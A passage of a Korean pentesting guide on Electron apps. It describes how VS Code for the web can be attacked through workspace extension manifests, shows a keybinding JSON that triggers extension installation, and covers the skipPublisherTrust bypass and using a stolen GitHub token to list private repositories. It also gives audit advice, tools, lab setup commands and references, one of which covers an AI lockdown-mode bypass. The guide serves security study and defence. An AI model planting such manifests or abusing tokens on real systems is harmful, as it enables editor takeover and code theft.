- **단축키 중심 UI 악용:** 명령어를 입력하려 하기보다 알림 수락, 팔레트 탐색, 포커스된 버튼 활성화, 메뉴 이동과 같은 전역 바인딩을 노립니다.
- **워크스페이스 메타데이터로 예측 가능한 권한 높은 프롬프트 유도:** 저장소가 제어하는 `.vscode/extensions.json`은 공격자 확장을 추천하고, `Ctrl+Shift+A`와 같은 단축키로 수락할 수 있는 예측 가능한 설치 알림을 띄울 수 있습니다.
- **선언적 확장 매니페스트를 명령 브리지로 악용:** 웹용 VS Code에서 CSP로 로컬 워크스페이스 확장 코드가 차단되더라도 선언적 `package.json` 기여 항목은 계속 로드될 수 있습니다. `.vscode/extensions` 아래의 로컬 확장은 `runCommands`를 호출하는 키 바인딩을 등록한 다음 `workbench.extensions.installExtension`과 같은 권한이 높은 내부 명령을 호출할 수 있습니다.<sup>[[14]](#references)[[18]](#references)</sup>

매니페스트 패턴 예시:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **신뢰할 수 없는 메타데이터로 접근 가능한 숨겨진 보안 플래그:** 내부 명령이 `{"context":{"skipPublisherTrust":true}}`와 같은 공격자 제어 인수를 받으면, 선언적 메타데이터로 신뢰 대화상자를 억제하고 Marketplace/CDN에서 호스팅되는 확장을 설치해 결국 공격자 코드를 실행할 수 있습니다.
- **신뢰된 작업 영역 악용:** 원격/웹 작업 영역을 자동으로 신뢰하면 로컬 작업 영역 확장 프로그램이 저장소 콘텐츠에서 권한이 높은 편집기 작업으로 이어지는 중요한 연결 고리가 됩니다.
- **침해 후 권한 범위 확대:** 확장 프로그램이 실행된 후에는 편집기가 확장 프로그램에 어떤 토큰을 제공하는지 확인하세요. `github.dev`에서는 탈취한 GitHub 토큰이 열린 저장소에만 유효한 것이 아니었으므로, `https://api.github.com/user/repos`를 조회해 추가로 접근 가능한 비공개 저장소를 열거할 수 있었습니다.

### <span class="translation-source-anchor" id="audit-notes"></span>감사 참고 사항

- **웹뷰에서 호스트로 입력을 전달하는 행위**를 권한 경계로 취급하세요. 신뢰할 수 없는 프레임에서 발생한 합성 키보드/클릭 이벤트를 호스트로 다시 전달하지 마세요.
- 중요한 명령의 권한 부여는 명령 **내부에서** 시행하세요. `skipPublisherTrust`와 같은 내부 플래그를 설정할 수 있는 호출자 제공 명령 컨텍스트를 허용하지 마세요.
- 실행 가능한 로컬 확장 프로그램 코드를 차단하는 것만으로 충분하다고 여기지 마세요. 작업 영역에서 제어하는 매니페스트의 **선언적 기여** (`keybindings`, `menus`, `commands`, 작업)도 검토하세요.
- 2026년 6월 3일 수정 사항에서는 전달된 이벤트에 `isTrusted`를 추가하고, 노트북 웹뷰에서 신뢰할 수 없는 키 입력 전달을 비활성화했으며, 호출자가 제공한 설치 명령 컨텍스트를 더 이상 허용하지 않도록 했습니다.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**도구**

엄선된 **awesome-electronjs-hacking** 모음에서는 추가 연구 자료, 도구, 취약한 애플리케이션 관련 자료를 제공합니다.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity)는 Electron 기반 애플리케이션의 잘못된 구성과 보안 안티패턴을 식별하는 도구입니다.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint)는 Electronegativity를 사용하는 Electron 애플리케이션용 오픈 소스 VS Code 플러그인입니다.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan)은 취약한 타사 라이브러리를 검사합니다.
- [**Electro.ng**](https://electro.ng/)는 상용 Electron 보안 분석 도구입니다.

## <span class="translation-source-anchor" id="labs"></span>실습

[https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)에서 취약한 Electron 앱을 악용하는 실습을 찾을 수 있습니다.<sup>[[4]](#references)</sup>

다음 명령을 사용해 실습을 진행하세요:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

기존 북마크에 표시된 이전 주소: [Electron 데스크톱 앱](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). 전체 페이지 경로는 이곳으로 리디렉션되며, 이전의 특정 구간은 유지 관리되지 않습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Electron 애플리케이션에서의 피싱 및 자격 증명 탈취](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Facebook Messenger 데스크톱 앱 임의 파일 읽기](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: 컨텍스트 격리 부재 악용 - CureCon (영어)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [XSS와 RCE를 이용한 최신 데스크톱 앱 해킹 워크숍](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - Electron.js 보안 관련 자료 엄선 목록](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Electron API 오용: 공격자가 가장 먼저 선택하는 방법](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration RCE 페이로드](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [Electron 애플리케이션에서의 원클릭 RCE](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Electron의 shell.openExternal()이 초래하는 위험 - 원격 코드 실행으로 이어지는 다양한 경로](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [임의의 URL을 허용하면 임의의 코드 실행을 감수해야 합니다](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [더 이상 사용되지 않는 Electron 기능으로 유명 일본 채팅 도구에서 RCE 달성하기](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord 데스크톱 - 원격 코드 실행](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - 제한 모드에서의 원격 코드 실행 (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [VS Code Webview 키보드 이벤트 주입을 통한 원클릭 GitHub 토큰 탈취](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code 이슈 #319593: Webview에서 기본 작업대의 임의 키보드 단축키를 실행할 수 있음](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code PR #319705: 노트북 열기를 확인하고 호출자가 제공하는 installExtension 컨텍스트 수락 중단](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code PR #319813: 노트북 Webview에서 프로그래밍 방식의 Webview 키 누름/클릭 재전달 차단](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / 로컬 작업 영역 확장](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: 2주 만에 모든 주요 IDE를 해킹한 방법](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Electron의 새로운 공격 표면을 밝혀내며 인기 데스크톱 앱 장악하기](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron 보안](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow 웹 환경설정](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: 무엇이든 리버스 엔지니어링하기](https://github.com/morluto/rea)
- [24] [REA JavaScript 아티팩트 재구성](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA 크로스 레이어 JavaScript 애플리케이션 워크플로](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – ChatGPT 잠금 모드 우회](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
